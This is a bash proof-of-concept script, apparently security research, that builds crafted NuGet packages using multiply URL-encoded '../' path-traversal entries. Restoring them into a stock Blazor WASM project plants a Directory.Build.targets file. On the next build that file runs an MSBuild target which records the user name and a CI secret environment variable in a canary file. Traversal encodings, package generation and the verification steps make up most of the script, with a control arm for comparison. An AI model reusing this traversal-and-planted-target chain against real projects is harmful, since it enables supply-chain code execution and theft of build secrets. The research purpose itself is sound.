#!/usr/bin/env bash
# E161 FINAL-WAVE macOS parity -- ROUTE 2 (transitive native asset in a stock Blazor WASM app
# -> <proj>/Directory.Build.targets, planted by build 1 and imported by build 2).
# Inert payloads only; everything under /tmp. Portable shasum/stat for BSD.
set -o pipefail
export DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1
export MSBUILDDISABLENODEREUSE=1 DOTNET_CLI_WORKLOAD_UPDATE_NOTIFY_DISABLE=1
DN="$HOME/e161-sdk/dotnet"
FIX="$(cd "$(dirname "$0")" && pwd)"
W=/tmp/e161-fw-mac
SDK=11.0.101
TFM=net11.0
NATIVE='runtimes/browser-wasm/native'
L1='%252e%252e%252f'
L3='%2525252e%2525252e%2525252f'
ROOT='%25252e%25252e%25252f'
export NUGET_PACKAGES="$W/nuget"
export DOTNET_CLI_HOME="$W/home"
SECRET="${E161_CI_SECRET:-}"

rm -rf "$W"; mkdir -p "$W/feed" "$W/fx" "$W/nuget" "$W/home" "$W/logs"
say() { echo "FW|$*"; }
sha() { if command -v sha256sum >/dev/null 2>&1; then sha256sum "$1" 2>/dev/null | cut -d' ' -f1; else shasum -a 256 "$1" 2>/dev/null | cut -d' ' -f1; fi; }
exists() { [ -e "$1" ] && echo yes || echo no; }
bytes() { if [ -f "$1" ]; then wc -c < "$1" | tr -d ' '; else echo 0; fi; }
secret_read() { if [ -n "$SECRET" ] && grep -Fq "secret=$SECRET" "$1" 2>/dev/null; then echo yes; else echo no; fi; }

say "RUN|utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)|host=$(uname -srm)|os=${RUNNER_OS:-local}"
"$DN" --list-sdks || true
say "SDK_PINNED=$SDK"

PAY="$W/fx/payload.targets"
cat > "$PAY" <<'X'
<Project>
  <Target Name="E161FwCanary" BeforeTargets="Build;CoreCompile">
    <WriteLinesToFile File="$(MSBuildThisFileDirectory)E161-FW-CANARY.txt"
      Lines="FW|CANARY|ran|project=$(MSBuildProjectFullPath)|user=$([System.Environment]::UserName)|utc=$([System.DateTime]::UtcNow.ToString('o'))|secret=$([System.Environment]::GetEnvironmentVariable('E161_CI_SECRET'))"
      Overwrite="true" />
  </Target>
</Project>
X
say "PAYLOAD|sha=$(sha "$PAY")|secret_env_len=${#SECRET}"

python3 "$FIX/mkpkg6.py" "$W/feed/Lab.FWMacWasmAtk.1.0.0.nupkg" Lab.FWMacWasmAtk 1.0.0 false None \
  "$NATIVE/${L1}${L1}${L1}${L3}${L3}${L3}Directory.Build.targets=$PAY" \
  "${ROOT}${ROOT}${ROOT}Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkpkg6.py" "$W/feed/Lab.FWMacWasmCtl.1.0.0.nupkg" Lab.FWMacWasmCtl 1.0.0 false None \
  "$NATIVE/Directory.Build.targets=$PAY" \
  "Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/mkwrap6.py" "$W/feed/Lab.FWMacWrapAtk.1.0.0.nupkg" Lab.FWMacWrapAtk 1.0.0 Lab.FWMacWasmAtk 1.0.0 "$TFM" >/dev/null
python3 "$FIX/mkwrap6.py" "$W/feed/Lab.FWMacWrapCtl.1.0.0.nupkg" Lab.FWMacWrapCtl 1.0.0 Lab.FWMacWasmCtl 1.0.0 "$TFM" >/dev/null
say "PACKAGES|count=$(ls "$W/feed" | wc -l | tr -d ' ')"

prep_root() {
  local root="$1"; mkdir -p "$root"
  printf '{ "sdk": { "version": "%s", "rollForward": "disable" } }\n' "$SDK" > "$root/global.json"
  cat > "$root/NuGet.config" <<N
<?xml version="1.0" encoding="utf-8"?>
<configuration><packageSources><clear /><add key="lab" value="$W/feed" /><add key="nuget.org" value="https://api.nuget.org/v3/index.json" /></packageSources></configuration>
N
}
addref() {
  python3 - "$1" "$2" <<'PY'
import sys
p, refs = sys.argv[1], sys.argv[2]
s = open(p, encoding='utf-8-sig').read()
s = s.replace('</Project>', '  <ItemGroup>\n' + refs + '\n  </ItemGroup>\n\n</Project>')
open(p, 'w', encoding='utf-8').write(s)
PY
}
run_arm() { # label root pkgid
  local label="$1" root="$2" pkg="$3" proj="$2/Victim" rc1 rc2 pl cy sr psha
  rm -rf "$root"; prep_root "$root"
  ( cd "$root" && "$DN" new blazorwasm -n Victim --no-restore > "$root/new.log" 2>&1 )
  addref "$proj/Victim.csproj" "<PackageReference Include=\"$pkg\" Version=\"1.0.0\" />"
  ( cd "$proj" && "$DN" build -nodeReuse:false -v:n > "$W/logs/$label-build1.log" 2>&1 ); rc1=$?
  pl=$(exists "$proj/Directory.Build.targets"); psha=$(sha "$proj/Directory.Build.targets")
  ( cd "$proj" && "$DN" build -nodeReuse:false -v:n > "$W/logs/$label-build2.log" 2>&1 ); rc2=$?
  cy=$(exists "$proj/E161-FW-CANARY.txt"); sr=$(secret_read "$proj/E161-FW-CANARY.txt")
  say "ARM|$label|build1_rc=$rc1|planted=$pl|plant_sha=$psha|build2_rc=$rc2|canary=$cy|secret_read=$sr"
  if [ "$pl" = yes ]; then say "PLANTLS|$label|bytes=$(bytes "$proj/Directory.Build.targets")|full=$proj/Directory.Build.targets"; fi
  if [ "$cy" = yes ]; then say "CANARYLINE|$label|$(sed -E 's/\|secret=.*/|secret=<redacted>/' "$proj/E161-FW-CANARY.txt" | head -1)"; fi
  local nfx targets
  nfx=$(find "$proj/obj" -path "*_framework*" -type f 2>/dev/null | wc -l | tr -d ' ')
  targets=$(find "$proj" -name "Directory.Build.targets" 2>/dev/null | sed "s#$proj/##" | tr '\n' ';')
  say "LEGIT|$label|obj_framework_files=$nfx|targets_files=[$targets]"
  [ "$rc1" != 0 ] && grep -h -i -e "error " -e "error:" "$W/logs/$label-build1.log" 2>/dev/null | sed 's/^ *//' | head -3 | sed "s/^/FW|ERR1|$label|/"
  [ "$rc2" != 0 ] && grep -h -i -e "error " -e "error:" "$W/logs/$label-build2.log" 2>/dev/null | sed 's/^ *//' | head -3 | sed "s/^/FW|ERR2|$label|/"
  return 0
}
run_arm "R2-MAC-ATK" "$W/atk" "Lab.FWMacWrapAtk"
run_arm "R2-MAC-CTL" "$W/ctl" "Lab.FWMacWrapCtl"
say "DONE|utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
exit 0
